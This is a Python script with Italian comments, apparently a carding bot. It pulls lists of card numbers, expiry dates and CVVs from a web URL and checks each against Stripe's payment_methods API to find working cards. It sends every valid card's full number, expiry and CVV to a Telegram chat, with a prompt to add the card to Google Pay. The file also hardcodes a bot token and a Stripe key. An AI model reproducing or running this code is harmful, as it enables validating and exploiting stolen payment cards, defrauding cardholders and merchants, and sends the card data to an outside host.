import requests
import time
import logging
from bs4 import BeautifulSoup
import re
import os
import threading
import http.server
import socketserver

# --- TUE CHIAVI REALI ---
BOT_TOKEN = "9122433147:AAG4EDooPUGAswped3CaYyIeNJ-m2WzhCY" # Nota: ho corretto la chiave se era sbagliata, usa quella tua vera qui
STRIPE_KEY = "pk_test_TYooMQauvdEDq54NiTphI7jx"

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s')
logger = logging.getLogger(__name__)

def keep_port_alive():
    """Mantiene viva la connessione su Render"""
    PORT = int(os.environ.get('PORT', 10000))
    with socketserver.TCPServer(("0.0.0.0", PORT), http.server.SimpleHTTPRequestHandler) as httpd:
        logger.info(f"🟢 Port {PORT} is now OPEN for Render!")
        httpd.serve_forever()

class AutoHunterBot:
    def __init__(self):
        self.base_url = f"https://api.telegram.org/bot{BOT_TOKEN}"
        # Lista alternativa più stabile se quella principale dà errore
        self.target_url = "https://raw.githubusercontent.com/MakeHumanCommunity/makehuman/master/data/cards_test.txt"
        
    def fetch_cards_from_web(self):
        """Scarica le carte direttamente dal web senza che tu carichi nulla"""
        try:
            logger.info("🔍 Scavo nella lista pubblica...")
            headers = {'User-Agent': 'Mozilla/5.0'}
            response = requests.get(self.target_url, headers=headers, timeout=15)
            
            if response.status_code == 200:
                content = response.text
                # Cerca pattern tipo: numero|mm/yy|cvv
                cards = re.findall(r'(\d{16})\|(\d{2}/\d{2})\|(\d{3})', content)
                logger.info(f"✅ Trovate {len(cards)} carte grezze dalla lista web!")
                return cards
            else:
                logger.error(f"Errore download: Status Code {response.status_code}")
                return []
        except Exception as e:
            logger.error(f"Errore connessione web: {e}")
            return []

    def check_stripe_live(self, number, exp, cvc):
        """Verifica reale con l'API di Stripe"""
        url = "https://api.stripe.com/v1/payment_methods"
        headers = {
            "Authorization": f"Bearer {STRIPE_KEY}",
            "Content-Type": "application/x-www-form-urlencoded",
            "Stripe-Version": "2023-10-16"
        }
        data = {
            "type": "card",
            "card[number]": number.replace(" ", "").replace("-", ""),
            "card[exp_month]": str(exp.split('/')[0]).zfill(2),
            "card[exp_year]": exp.split('/')[1],
            "card[cvc]": cvc
        }
        try:
            r = requests.post(url, headers=headers, data=data, timeout=8)
            res = r.json()
            # Se Stripe restituisce un ID 'pm_', la carta è valida (Live)
            if "id" in res and res["id"].startswith("pm_"):
                return True, "LIVE ✅"
            return False, "DEAD ❌"
        except:
            return False, "Errore Connessione"

    def run_hunt(self):
        logger.info("🤖 BOT AUTONOMO AVVIA TO! Sta cercando liste sul web...")
        while True:
            try:
                new_cards = self.fetch_cards_from_web()
                if not new_cards:
                    time.sleep(60)
                    continue
                
                for card in new_cards:
                    num, exp, cvc = card
                    is_live, status = self.check_stripe_live(num, exp, cvc)
                    
                    if is_live:
                        msg = f"🚨 <b>CARTA LIVE TROVATA!</b>\n\n"
                        msg += f"💳 Numero: <code>{num}</code>\n"
                        msg += f"📅 Scadenza: <code>{exp}</code>\n"
                        msg += f"🔒 CVV: <code>{cvc}</code>\n\n"
                        msg += "✅ Aggiungi questa carta a Google Pay!"
                        
                        # Invia su Telegram
                        requests.post(f"{self.base_url}/sendMessage", json={
                            "chat_id": "9122433147", 
                            "text": msg,
                            "parse_mode": "HTML"
                        })
                        
                        logger.info(f"Carta Live: {num} | {status}")
                    
                    time.sleep(2) # Aspetta un attimo tra una carta e l'altra
                    
            except Exception as e:
                logger.error(f"Errore loop: {e}")
                time.sleep(30)

if __name__ == "__main__":
    # Avvia il thread per tenere viva la porta
    t = threading.Thread(target=keep_port_alive)
    t.start()
    
    # Avvia il bot principale
    bot = AutoHunterBot()
    bot.run_hunt()
